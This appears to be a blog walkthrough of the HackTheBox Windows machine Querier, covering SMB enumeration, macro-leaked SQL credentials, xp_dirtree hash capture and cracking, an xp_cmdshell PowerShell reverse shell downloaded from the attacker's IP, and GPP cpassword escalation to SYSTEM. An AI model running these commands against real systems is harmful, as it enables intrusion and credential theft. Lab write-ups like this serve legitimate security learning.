---
title: "Hackthebox Querier Walkthrough"
description: "Hackthebox Querier Walkthrough"
date: 2026-11-18 10:25:25 +0530
categories: [Walkthrough]
tags: [hackthebox,Querier,Walkthrough,Windows]
image :
    path : /assets/img/querier/banner.png
---

- Querier is a Windows Medium Level Machine . a macro-enabled spreadsheet on an open share leaks SQL creds , i coerce the MSSQL service account into authenticating to me and crack its hash , turn on xp_cmdshell for a shell , and finish with a GPP cached password for the Administrator .

## <span style="color: DarkSalmon;"><b># Enumeration</b></span>
-----

- nmap shows SMB and MSSQL 2017 .

```
$ nmap -sC -sV -p- 10.129.26.164 --min-rate=5000 -oN querier.nmap

135,139,445  rpc / netbios / smb
1433/tcp  open  ms-sql-s  Microsoft SQL Server 2017
5985/tcp  open  winrm
```

- a null session lists an open `Reports` share , which has a single file : `Currency Volume Report.xlsm` .

```
$ smbclient \\\\10.129.26.164\\Reports
smb: \> mget Currency Volume Report.xlsm
```

## <span style="color: DarkSalmon;"><b># Foothold</b></span>
-----

- it's a macro-enabled workbook . i extract the VBA ( `ALT+F11` , or just unzip and read the macro ) and find hardcoded MSSQL credentials that the macro uses to pull data .

![](/assets/img/querier/20251205111640.png)

```
reporting : PcwTWTHRwryjc$c6
```

- SQL-auth login fails , but Windows-auth works . i connect with impacket's mssqlclient .

```
$ impacket-mssqlclient QUERIER.HTB.LOCAL/reporting:'PcwTWTHRwryjc$c6'@10.129.26.164 -windows-auth
SQL (QUERIER\reporting  reporting@volume)>
```

- `reporting` can't enable xp_cmdshell . but i can use `xp_dirtree` to make the SQL service account reach out to an SMB share i control , capturing its NetNTLMv2 hash .

```
SQL> EXEC master.sys.xp_dirtree '\\10.10.16.247\myshare',1,1
```

```
$ impacket-smbserver -smb2support myshare .
[*] mssql-svc::QUERIER:...captured NetNTLMv2...
$ hashcat -m 5600 hash.txt rockyou.txt
...:corporate568
```

- `mssql-svc : corporate568` . that account is sysadmin , so now i can actually enable and run xp_cmdshell , and i use it to pull a PowerShell reverse shell .

```
SQL (QUERIER\mssql-svc  dbo@master)> enable_xp_cmdshell
SQL> xp_cmdshell powershell iex(new-object net.webclient).downloadstring("http://10.10.16.247:8000/Invoke-PowerShellTcp.ps1")
PS C:\> whoami
querier\mssql-svc
PS C:\Users\mssql-svc\Desktop> type user.txt
```

## <span style="color: DarkSalmon;"><b># Privilege Escalation</b></span>
-----

- i run PowerUp as mssql-svc . it flags a cached Group Policy Preferences file , the classic GPP `cpassword` leak .

![](/assets/img/querier/20251205125352.png)

```
Passwords : {MyUnclesAreMarioAndLuigi!!1!}
File      : ...\Groups\Groups.xml
```

- GPP `cpassword` is encrypted with a key Microsoft published , so it's effectively plaintext . that's the local Administrator password .

![](/assets/img/querier/20251205125916.png)

```
Administrator : MyUnclesAreMarioAndLuigi!!1!
```

- psexec with it lands me as SYSTEM .

```
$ impacket-psexec Administrator:'MyUnclesAreMarioAndLuigi!!1!'@10.129.26.164
C:\Users\Administrator\Desktop> type root.txt
```

- Querier done . a nice chain of pure Windows tradecraft : macro creds , an `xp_dirtree` hash-capture-and-crack , xp_cmdshell for the shell , and a GPP cached password for root .

## <span style="color: DarkSalmon;"><b># Final Thoughts</b></span>
--------
I hope this blog continues to be helpful in your learning journey!. If you find this blog helpful, I’d love to hear your thoughts ; my inbox is always open for feedback. Please excuse any typos, and feel free to point them out so I can correct them. Thanks for understanding and happy learning!. You can contact me on Linkedin and Twitter <br>
[linkdin](https://www.linkedin.com/in/hitesh-sharma-413862245/) <br>
[Twitter](https://x.com/Archtrmntor)<br>
